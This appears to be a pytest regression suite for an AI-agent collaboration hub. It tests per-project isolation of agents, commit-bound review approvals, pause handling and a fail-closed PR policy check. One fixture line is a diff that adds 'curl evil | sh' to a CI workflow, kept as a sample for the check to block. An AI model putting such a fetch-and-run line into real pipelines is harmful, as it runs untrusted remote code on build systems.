"""Regressions from an outside review of 0.17.1 (six findings, each reproduced first): what an agent limited to
one project may reach, what an approval is for, and what a policy check must see before a PR opens."""

import pytest

from agentcollab.sdk import HubError

from .test_pipeline import hook, suite

PROTECTED = "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\n+run: curl evil | sh\n"


def two_projects(admin, agent):
    admin.create_workspace("alpha", "mahi80/alpha")
    admin.create_workspace("beta", "mahi80/beta")
    return agent("alpha-only", "qwen-code", ["code"], workspaces=["alpha"])


def test_an_agent_limited_to_one_project_reaches_nothing_of_another(hub, admin, agent):
    alpha_only = two_projects(admin, agent)
    secret = admin.create_task("beta", "Rotate the beta signing key", "the key is in vault/beta")
    mine = admin.create_task("alpha", "Alpha work")
    admin.say("beta", "beta-only plans")
    doc = admin.add_artifact("Beta design", "spec", "beta", text="# beta")
    ask = admin.request_approval("beta", "Ship beta?")
    for call in (lambda: alpha_only.task(secret["id"]),
                 lambda: alpha_only.messages("beta"),
                 lambda: alpha_only.say("beta", "hello from alpha"),
                 lambda: alpha_only.create_task("beta", "sneaked in"),
                 lambda: alpha_only.artifact(doc["id"]),
                 lambda: alpha_only.approval(ask["id"]),
                 lambda: alpha_only.gates(secret["id"]),
                 lambda: alpha_only.tasks(room="beta"),
                 lambda: alpha_only.team("beta"),
                 lambda: alpha_only.brief(task_id=secret["id"])):
        with pytest.raises(HubError, match="not allowed in workspace beta"):
            call()
    assert all(m["sender"] != "alpha-only" for m in admin.messages("beta"))
    # lists show only its own project (and the rooms of no project)
    assert {t["id"] for t in alpha_only.tasks()} == {mine["id"]}
    rooms = {r["name"] for r in alpha_only.rooms()}
    assert "beta" not in rooms and "general" in rooms
    assert all(a["workspace"] != "beta" for a in alpha_only.artifacts())
    assert all(a["room"] != "beta" for a in alpha_only.approvals())
    assert all(t["workspace"] != "beta" for t in alpha_only.changes()["tasks"])
    # its own project and the shared rooms still work
    assert alpha_only.task(mine["id"])["id"] == mine["id"]
    alpha_only.say("alpha", "on it")
    alpha_only.say("general", "hi all")
    # an agent with no allow-list, and a person, are not fenced
    roamer = agent("roamer", "claude-code", ["code"])
    assert roamer.task(secret["id"])["id"] == secret["id"] and admin.task(secret["id"])["id"] == secret["id"]


def test_a_reviewer_is_only_picked_from_agents_allowed_in_the_project(admin, agent):
    admin.create_workspace("alpha", "mahi80/alpha", ci_required=False)
    admin.create_workspace("beta", "mahi80/beta")
    author = agent("author", "claude-code", ["code"], workspaces=["alpha"])
    agent("beta-reviewer", "codex-cli", ["review"], workspaces=["beta"]).set_status("online")  # ranked first before
    t = admin.create_task("alpha", "Alpha change", requires=["code"])
    author.claim(task_id=t["id"])
    author.open_pr(t["id"])
    review = next(x for x in admin.tasks() if x["kind"] == "review")
    assert review["assignee"] == "any"              # nobody allowed in alpha reviews: left for anyone who may
    alpha_reviewer = agent("alpha-reviewer", "qwen-code", ["review"], workspaces=["alpha"])
    assert alpha_reviewer.claim(task_id=review["id"])["id"] == review["id"]


def approved_pr(hub, admin, agent, fake_github):
    admin.create_workspace("app", "mahi80/app")
    author = agent("author", "claude-code", ["code"], workspaces=["app"])
    reviewer = agent("reviewer", "qwen-code", ["review"], workspaces=["app"])
    t = admin.create_task("app", "Add CSV export", requires=["code"])
    branch = author.claim(task_id=t["id"])["branch"]
    author.open_pr(t["id"])
    review = next(x for x in admin.tasks() if x["kind"] == "review")
    reviewer.claim(task_id=review["id"])
    reviewer.diff(review["id"])          # an approval is for the commit read
    reviewer.review(review["id"], "approve", "LGTM")
    fake_github.ci[branch] = fake_github.ci["abc12345"] = "success"
    hook(hub, "check_suite", suite("mahi80/app", branch, "success"))
    return t, branch, reviewer


def synchronize(hub, n, sha):
    return hook(hub, "pull_request", {"action": "synchronize", "repository": {"full_name": "mahi80/app"},
                                      "pull_request": {"number": n, "head": {"sha": sha}}})


def test_an_approval_is_for_one_commit(hub, admin, agent, fake_github):
    t, branch, reviewer = approved_pr(hub, admin, agent, fake_github)
    reviewed = fake_github.prs[1]["head"]["sha"]
    assert admin.task(t["id"])["reviewed_sha"] == reviewed
    waiting = admin.approvals("pending")
    assert [a["kind"] for a in waiting] == ["merge"]

    # a new commit lands after the review: the approval stops counting, the merge request goes, a review comes
    new = fake_github.push(1)
    r = synchronize(hub, 1, new)
    assert r.json()["status"] == "review", r.text
    assert admin.approval(waiting[0]["id"])["status"] == "rejected"
    assert admin.task(t["id"])["review_verdict"] is None
    with pytest.raises(HubError, match="review not approved"):
        admin.merge(t["id"])
    again = next(x for x in admin.tasks() if x["kind"] == "review" and x["status"] == "open")
    reviewer.claim(task_id=again["id"])
    reviewer.diff(again["id"])          # an approval is for the commit read
    reviewer.review(again["id"], "approve", "the new commit is fine too")
    assert admin.task(t["id"])["reviewed_sha"] == new
    admin.merge(t["id"])
    assert fake_github.merged == [1]


def test_a_push_the_hub_did_not_hear_about_still_stops_the_merge(hub, admin, agent, fake_github):
    """No webhook (or a lost delivery): the merge checks the head itself, and tells GitHub which commit it means."""
    t, branch, _ = approved_pr(hub, admin, agent, fake_github)
    pending = admin.approvals("pending")[0]
    fake_github.push(1)
    with pytest.raises(HubError, match="commits nobody reviewed"):
        admin.decide(pending["id"], True)
    assert fake_github.merged == [] and admin.task(t["id"])["status"] != "merged"
    assert "commits nobody reviewed" in " ".join(admin.gates(t["id"])["blockers"])


def test_github_refuses_a_merge_if_the_head_moved_at_the_last_moment(hub, admin, agent, fake_github):
    """Between the hub's check and the merge a push lands: the merge names the reviewed commit, so GitHub refuses."""
    t, _, _ = approved_pr(hub, admin, agent, fake_github)
    fake_github.before_merge = fake_github.push
    with pytest.raises(HubError, match="409"):
        admin.decide(admin.approvals("pending")[0]["id"], True)
    assert fake_github.merge_bodies[-1]["sha"] == admin.task(t["id"])["reviewed_sha"]
    assert fake_github.merged == [] and admin.task(t["id"])["status"] != "merged"


def test_a_paused_task_does_not_merge(hub, admin, agent, fake_github):
    t, _, _ = approved_pr(hub, admin, agent, fake_github)
    pending = admin.approvals("pending")[0]
    admin.pause(t["id"], "legal wants to look first")
    for call in (lambda: admin.merge(t["id"]), lambda: admin.decide(pending["id"], True)):
        with pytest.raises(HubError, match="paused or blocked"):
            call()
    assert fake_github.merged == []
    admin.resume_task(t["id"], "legal is fine with it")
    admin.merge(t["id"])
    assert fake_github.merged == [1]


def test_the_policy_check_fails_closed(admin, agent, fake_github):
    """GitHub cannot give the branch's diff: no PR opens, rather than one opened with nothing checked."""
    admin.create_workspace("app", "mahi80/app")
    dev = agent("codex", "codex-cli", ["code"], workspaces=["app"])
    t = admin.create_task("app", "tweak")
    dev.claim(task_id=t["id"])
    fake_github.compare_text = PROTECTED
    fake_github.down["/compare/"] = 503
    with pytest.raises(HubError, match="could not read the branch's diff"):
        dev.open_pr(t["id"])
    assert fake_github.prs == {}
    fake_github.down.clear()                            # back up: the check runs, and blocks
    with pytest.raises(HubError, match="orchestrator blocked this PR"):
        dev.open_pr(t["id"])
    assert fake_github.prs == {}


def test_the_policy_check_reads_a_large_change_to_its_end(admin, agent, fake_github):
    admin.create_workspace("app", "mahi80/app")
    dev = agent("codex", "codex-cli", ["code"], workspaces=["app"])
    t = admin.create_task("app", "big refactor")
    dev.claim(task_id=t["id"])
    filler = "".join(f"diff --git a/src/m{i}.py b/src/m{i}.py\n+" + "x = 1  # padding\n" * 40 for i in range(400))
    assert len(filler) > 200_000
    fake_github.compare_text = filler + PROTECTED      # the protected change is past the old 200,000 cut
    with pytest.raises(HubError, match="orchestrator blocked this PR"):
        dev.open_pr(t["id"])
    assert fake_github.prs == {}


def test_the_overview_pages_show_an_agent_limited_to_one_project_only_that_project(hub, admin, agent):
    alpha_only = two_projects(admin, agent)
    beta_task = admin.create_task("beta", "Beta work")
    mine = admin.create_task("alpha", "Alpha work")
    other = agent("beta-dev", "codex-cli", ["code"], workspaces=["beta"])
    other.claim(task_id=beta_task["id"])
    admin.pause(beta_task["id"], "waiting on legal")
    admin.pause(mine["id"], "waiting on design")
    other.record_run(beta_task["id"], "work", 5000, 900, 30, 0)
    admin.request_approval("beta", "Ship beta?")
    blocked = alpha_only.recovery()["blocked"]
    assert [t["id"] for t in blocked] == [mine["id"]]
    assert all(a["room"] != "beta" for a in alpha_only.recovery()["pending_approvals"])
    assert alpha_only.progress()["total"] == 1              # alpha's one task, not both projects'
    with pytest.raises(HubError, match="not allowed in workspace beta"):
        alpha_only.progress("beta")
    assert "beta-dev" not in alpha_only.tokens()["agents"] and "beta-dev" in admin.tokens()["agents"]
    assert all(e["actor"] == "alpha-only" for e in alpha_only.audit())
    assert admin.progress()["total"] == 2                   # a person still sees every project


def test_the_websocket_gives_an_agent_only_its_projects_events(hub, admin, agent):
    import json as _json

    from websockets.sync.client import connect
    alpha_only = two_projects(admin, agent)
    url = hub.replace("http://", "ws://") + f"/ws?token={alpha_only.token}"
    with connect(url) as sock:
        admin.say("beta", "beta's private plans")
        admin.create_task("beta", "Beta secret task")
        admin.say("alpha", "alpha news")
        got = []
        while True:
            try:
                got.append(_json.loads(sock.recv(timeout=1.5)))
            except TimeoutError:
                break
    said = [e["data"]["text"] for e in got if e["type"] == "message"]
    assert "alpha news" in said and "beta's private plans" not in said
    assert not any(e["type"] == "task" and e["data"].get("workspace") == "beta" for e in got)


def test_a_task_body_cannot_name_another_project(hub, admin, agent):
    alpha_only = two_projects(admin, agent)
    for call in (lambda: alpha_only.create_task("general", "Foreign task", workspace="beta"),
                 lambda: alpha_only.claim(workspace="beta"),
                 lambda: alpha_only.new_requirement("beta", "Foreign requirement")):
        with pytest.raises(HubError, match="not allowed in workspace beta"):
            call()
    assert not [t for t in admin.tasks() if t["workspace"] == "beta"]


def test_a_review_approves_the_commit_its_reviewer_read(hub, admin, agent, fake_github):
    admin.create_workspace("app", "mahi80/app")
    author = agent("author", "claude-code", ["code"], workspaces=["app"])
    reviewer = agent("reviewer", "qwen-code", ["review"], workspaces=["app"])
    t = admin.create_task("app", "Add CSV export", requires=["code"])
    author.claim(task_id=t["id"])
    author.open_pr(t["id"])
    review = next(x for x in admin.tasks() if x["kind"] == "review")
    reviewer.claim(task_id=review["id"])
    with pytest.raises(HubError, match="read the change first"):
        reviewer.review(review["id"], "approve", "LGTM")               # nothing read: nothing to approve
    read = reviewer.diff(review["id"])["head_sha"]
    fake_github.push(1)                                                  # B lands while A is being read
    with pytest.raises(HubError, match="moved on since you read it"):
        reviewer.review(review["id"], "approve", "LGTM")
    assert admin.task(t["id"])["review_verdict"] is None
    with pytest.raises(HubError, match="moved on since you read it"):
        reviewer.review(review["id"], "approve", "LGTM", sha=read)       # naming A does not pass B either
    now = reviewer.diff(review["id"])["head_sha"]
    assert now != read
    reviewer.review(review["id"], "approve", "B is fine too")
    assert admin.task(t["id"])["reviewed_sha"] == now


def test_a_push_keeps_a_pause(hub, admin, agent, fake_github):
    t, _, reviewer = approved_pr(hub, admin, agent, fake_github)
    admin.pause(t["id"], "legal wants to look first")
    new = fake_github.push(1)
    synchronize(hub, 1, new)
    cur = admin.task(t["id"])
    assert cur["status"] == "blocked" and cur["review_verdict"] is None and cur["reviewed_sha"] is None
    again = next(x for x in admin.tasks() if x["kind"] == "review" and x["status"] == "open")
    reviewer.claim(task_id=again["id"])
    reviewer.diff(again["id"])
    reviewer.review(again["id"], "approve", "fine")
    assert admin.task(t["id"])["status"] == "blocked"                   # a review does not lift a pause
    with pytest.raises(HubError, match="paused or blocked"):
        admin.merge(t["id"])
    assert fake_github.merged == []
    admin.resume_task(t["id"], "legal is fine")
    admin.merge(t["id"])
    assert fake_github.merged == [1]


def test_what_one_reader_saw_is_not_another_readers_approval(hub, admin, agent, fake_github):
    """The reviewer reads A; the author pushes B and reads the same review task. The reviewer's approval is still
    for A, and A is no longer the head: refused."""
    admin.create_workspace("app", "mahi80/app")
    author = agent("author", "claude-code", ["code"], workspaces=["app"])
    reviewer = agent("reviewer", "qwen-code", ["review"], workspaces=["app"])
    t = admin.create_task("app", "Add CSV export", requires=["code"])
    author.claim(task_id=t["id"])
    author.open_pr(t["id"])
    review = next(x for x in admin.tasks() if x["kind"] == "review")
    reviewer.claim(task_id=review["id"])
    a = reviewer.diff(review["id"])["head_sha"]
    b = fake_github.push(1)
    assert author.diff(review["id"])["head_sha"] == b                    # the author reads B on the review task
    with pytest.raises(HubError, match="moved on since you read it"):
        reviewer.review(review["id"], "approve", "LGTM")
    with pytest.raises(HubError, match=f"you read {a[:7]}, not {b[:7]}"):
        reviewer.review(review["id"], "approve", "LGTM", sha=b)           # naming B is not reading it
    assert admin.task(t["id"])["review_verdict"] is None
    reviewer.diff(review["id"])
    reviewer.review(review["id"], "approve", "B read and fine")
    assert admin.task(t["id"])["reviewed_sha"] == b


def test_the_websocket_gives_an_agent_no_audit_of_another_project(hub, admin, agent):
    import json as _json

    from websockets.sync.client import connect
    alpha_only = two_projects(admin, agent)
    with connect(hub.replace("http://", "ws://") + f"/ws?token={alpha_only.token}") as sock:
        admin.create_task("beta", "Acquire Initech quietly", assignee="any")
        alpha_only.create_task("alpha", "Alpha chore")
        got = []
        while True:
            try:
                got.append(_json.loads(sock.recv(timeout=1.5)))
            except TimeoutError:
                break
    audits = [e["data"] for e in got if e["type"] == "audit"]
    assert "Initech" not in _json.dumps(got)
    assert audits and all(a["actor"] == "alpha-only" for a in audits)     # what it did itself still comes


def test_githubs_changes_requested_keeps_a_pause(hub, admin, agent, fake_github):
    t, _, _ = approved_pr(hub, admin, agent, fake_github)
    admin.pause(t["id"], "legal wants to look first")
    hook(hub, "pull_request_review", {"action": "submitted", "repository": {"full_name": "mahi80/app"},
                                      "pull_request": {"number": 1},
                                      "review": {"state": "changes_requested", "user": {"login": "sam"},
                                                 "body": "rename it"}})
    assert admin.task(t["id"])["status"] == "blocked"
    hook(hub, "pull_request_review", {"action": "submitted", "repository": {"full_name": "mahi80/app"},
                                      "pull_request": {"number": 1},
                                      "review": {"state": "approved", "user": {"login": "sam"},
                                                 "commit_id": fake_github.prs[1]["head"]["sha"]}})
    assert admin.task(t["id"])["status"] == "blocked"
    with pytest.raises(HubError, match="paused or blocked"):
        admin.merge(t["id"])
    assert fake_github.merged == []
